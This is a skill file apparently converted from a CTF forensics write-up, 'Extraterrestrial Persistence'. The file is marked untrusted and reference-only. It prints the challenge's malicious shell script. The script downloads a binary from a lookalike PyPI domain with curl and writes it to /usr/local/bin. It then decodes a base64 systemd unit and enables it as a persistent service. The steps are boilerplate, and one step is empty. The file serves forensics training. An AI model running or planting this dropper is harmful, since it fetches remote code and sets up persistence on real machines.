---
id: challenge-extraterrestrial-persistence-b2445b
name: Extraterrestrial Persistence
description: Public ctf 11 write-up for Extraterrestrial Persistence.
category: forensics
triggers: [extraterrestrial persistence, general, ctf 11, extraterrestrial, persistence]
tools: [curl]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-f1913eaafef8
source_type: challenge
version: 1.0.0
level: technique
depends_on: [forensics-category-overview]
references: [skill:forensics-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Extraterrestrial Persistence

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-f1913eaafef8.json` (`TECH-881829785B091694`)
**Source validation:** `imported`

## When to use

- Extraterrestrial Persistence
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
n=`whoami`
h=`hostname`
path='/usr/local/bin/service'
if [["$n" != "pandora" && "$h" != "linux_HQ"]]; then exit; fi

curl https://files.pypi-install.com/packeges/service -o $path

chmod +x $path

echo -e "W1VuaXRdCkRlc2NyaXB0aW9uPUhUQnt0aDNzM180bDEzblNfNHIzX3MwMDAwMF9iNHMxY30KQWZ0ZXI9bmV0d29yay50YXJnZXQgbmV0d29yay1vbmxpbmUudGFyZ2V0CgpbU2VydmljZV0KVHlwZT1vbmVzaG90ClJlbWFpbkFmdGVyRXhpdD15ZXMKCkV4ZWNTdGFydD0vdXNyL2xvY2FsL2Jpbi9zZXJ2aWNlCkV4ZWNTdG9wPS91c3IvbG9jYWwvYmluL3NlcnZpY2UKCltJbnN0YWxsXQpXYW50ZWRCeT1tdWx0aS11c2VyLnRhcmdldA=="|base64 --decode > /usr/lib/systemd/system/service.service

systemctl enable service.service
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** W1VuaXRdCkRlc2NyaXB0aW9uPUhUQnt0aDNzM180bDEzblNfNHIzX3MwMDAwMF9iNHMxY30KQWZ0ZXI9bmV0d29yay50YXJnZXQgbmV0d29yay1vbmxpbmUudGFyZ2V0CgpbU2VydmljZV0KVHlwZT1vbmVzaG90ClJlbWFpbkFmdGVyRXhpdD15ZXMKCkV4ZWNTdGFydD0vdXNyL2xvY2FsL2Jpbi9zZXJ2aWNlCkV4ZWNTdG9wPS91c3IvbG9jYWwvYmluL3NlcnZpY2UKCltJbnN0YWxsXQpXYW50ZWRCeT1tdWx0aS11c2VyLnRhcmdldA== [Unit] Description=<REDACTED_FLAG> After=network.target network-online.target [Service] Type=oneshot RemainAfterExit=yes ExecStart=/usr/local/bin/service ExecStop=/usr/loc

### 3. Documented command 3

Run the documented command 3 and inspect its output.

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
